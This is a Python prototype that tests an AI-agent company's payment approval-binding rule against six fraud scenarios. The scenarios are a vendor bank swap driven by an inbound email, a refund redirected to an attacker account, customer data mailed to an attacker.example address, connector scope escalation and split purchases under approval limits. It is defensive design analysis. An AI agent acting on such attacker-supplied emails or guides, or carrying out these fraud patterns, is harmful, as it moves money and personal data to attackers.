"""Prototype of the plan's section 6 approval-binding rule, and the attacker-controlled
fields it does and does not cover.

Plan text (Agent_Company_Architecture.md line 142):
  "Bind approval to business, vendor, action, amount, currency, time period, maximum
   volume, request digest and expiry. Recheck authority immediately before execution.
   A changed beneficiary, destination, scope or material term invalidates approval."

The binding list names nine fields. Beneficiary, destination and scope appear only in the
invalidation sentence, which compares the executed action against the approved one. Nothing
in the plan says where the beneficiary comes from or who may change it before the request is
formed. This prototype implements the rule literally (two digest variants) and runs attack
scenarios through it. Run: python3 -I approval_binding.py
"""
import hashlib, json, copy
from dataclasses import dataclass, field, asdict

BOUND = ["business", "vendor", "action", "amount_cents", "currency", "period",
         "max_volume", "expiry"]  # + request_digest

def digest(obj):
    return hashlib.sha256(json.dumps(obj, sort_keys=True).encode()).hexdigest()[:16]

# ---- state the agents can write -------------------------------------------------
# Vendor master data: the plan's "approved vendors" live in Venture/GM memory (line 95);
# no rule in the plan gates who may edit a vendor's remittance details.
vendor_master = {
    "acme-data": {"name": "Acme Data LLC", "remit": {"rail": "ach", "routing": "021000021",
                                                    "account": "111122223333"}},
}
customers = {
    "cus_1": {"email": "alice@example.com", "orders": ["ord_9"], "charge": "ch_alice"},
    "cus_2": {"email": "bob@example.com", "orders": ["ord_7"], "charge": "ch_bob"},
}

def make_request(business, vendor_id, action, amount, extra=None, resolve_payee=False):
    req = {"business": business, "vendor": vendor_id, "action": action,
           "amount_cents": amount, "currency": "USD", "period": "2026-12",
           "max_volume": 1, "expiry": "2026-12-01T00:00Z"}
    if extra:
        req.update(extra)
    if resolve_payee and action == "pay_vendor":
        req["beneficiary"] = copy.deepcopy(vendor_master[vendor_id]["remit"])
    return req

def approve(req):
    a = {k: req[k] for k in BOUND}
    a["request_digest"] = digest(req)
    return a

def execute(approval, req, resolve_at_exec):
    """Gateway check: literal rule. resolve_at_exec() returns the real-world destination
    the adapter will use (vendor remit, refund target, mail recipients, OAuth scopes)."""
    for k in BOUND:
        if approval[k] != req[k]:
            return "DENY (bound field %s changed)" % k
    if approval["request_digest"] != digest(req):
        return "DENY (request digest changed)"
    return "ALLOW -> " + json.dumps(resolve_at_exec())

def show(title, outcome, attacker_gets):
    print(f"  {title}\n    gateway: {outcome}\n    attacker-controlled outcome: {attacker_gets}")

print("Bound fields:", BOUND + ["request_digest"])
print("Not in the binding list: beneficiary/remittance account, refund destination,"
      " message recipients, OAuth/connector scopes, ship-to address, related-request aggregate\n")

# S1: BEC before the request exists. Inbound email 'our bank changed' -> worker edits vendor
# master; GM then requests payment. Digest variant that resolves payee into the request.
print("S1 vendor-bank swap from an inbound email BEFORE the request is formed")
vendor_master["acme-data"]["remit"] = {"rail": "ach", "routing": "026009593", "account": "ATTACKER-999"}
req = make_request("biz-A", "acme-data", "pay_vendor", 1500, resolve_payee=True)
appr = approve(req)
show("digest includes resolved beneficiary", execute(appr, req, lambda: req["beneficiary"]),
     "payment to ATTACKER-999; approval is valid because the digest binds the attacker's account")
vendor_master["acme-data"]["remit"] = {"rail": "ach", "routing": "021000021", "account": "111122223333"}

# S2: swap AFTER approval, digest over the request as submitted (vendor referenced by id)
print("S2 vendor-bank swap AFTER approval, request references vendor by id (no resolved payee)")
req = make_request("biz-A", "acme-data", "pay_vendor", 1500, resolve_payee=False)
appr = approve(req)
vendor_master["acme-data"]["remit"]["account"] = "ATTACKER-999"
show("digest over submitted request", execute(appr, req, lambda: vendor_master["acme-data"]["remit"]),
     "payment to ATTACKER-999; nothing bound changed, so 'changed beneficiary' is never detected")
vendor_master["acme-data"]["remit"]["account"] = "111122223333"

# S3: refund destination. Hold state permits 'explicitly scoped ... refunds' (line 81).
print("S3 refund to a destination named in a support email")
req = make_request("biz-A", "customer", "refund", 4900,
                   extra={"case": "case-77", "destination": {"rail": "ach", "account": "ATTACKER-999"}})
appr = approve(req)
show("refund action with destination taken from the inbound message",
     execute(appr, req, lambda: req["destination"]),
     "$49.00 refund to ATTACKER-999 although the customer paid by card ch_alice."
     " Stripe would force the original card; the treasury executor/ACH path would not")

# S4: recipients. Mail.Send is a $0 action; amount/period/volume checks are vacuous.
print("S4 support reply: requester claims to be Bob from a new address")
req = make_request("biz-A", "microsoft-graph", "send_mail", 0,
                   extra={"to": ["bob.newaddress@attacker.example"], "body_ref": "orders:cus_2"})
appr = approve(req)
show("reply-to-sender recipient", execute(appr, req, lambda: {"to": req["to"], "data": customers["cus_2"]}),
     "Bob's order history and charge id mailed to the attacker; every bound field is satisfied")

# S5: connector scope escalation. $0 activation; amount-based authority never triggers.
print("S5 connector re-scope suggested by a vendor setup guide")
req = make_request("biz-A", "shopify", "activate_connector", 0,
                   extra={"scopes": ["read_orders", "read_customers", "write_customers", "write_orders"]})
appr = approve(req)
show("platform team activates 'matching approved pattern'",
     execute(appr, req, lambda: {"granted": req["scopes"]}),
     "write_customers granted; GM $20 limit, director $60, CEO $100 are all irrelevant at $0")

# S6: split purchases under the GM limit. F and the GM limit are recomputed after every
# reservation (section 7 rules); the pilot category cap ($200 at opening) still applies.
print("S6 split one $150 vendor purchase into GM-sized pieces (opening: B=$500, O=$0)")
import math
B, O, pilot_left, total, n = 50000, 0, 20000, 0, 0
target = 15000            # one $150 purchase: would need the director (limit $60) or CEO ($100) -> owner
while total < target:
    reserve = max(10000, math.ceil(B * 0.20))
    F = max(0, B - reserve - O)
    gm_limit = min(5000, (F * 500) // 10000)
    amt = min(gm_limit, target - total, pilot_left)
    if amt <= 0: break
    req = make_request("biz-A", "acme-data", "pay_vendor", amt, extra={"invoice": f"INV-{n}"}, resolve_payee=True)
    if execute(approve(req), req, lambda: None).startswith("ALLOW"):
        O += amt; pilot_left -= amt; total += amt; n += 1
print(f"    {n} invoices, each at or under the recomputed GM limit, total ${total/100:.2f} approved by the GM alone;"
      " a single $150 request would exceed the CEO's $100 opening limit."
      " Policy has rolling_30d_discretionary_cap_cents: null and 'related' aggregation is the requester's own judgment")
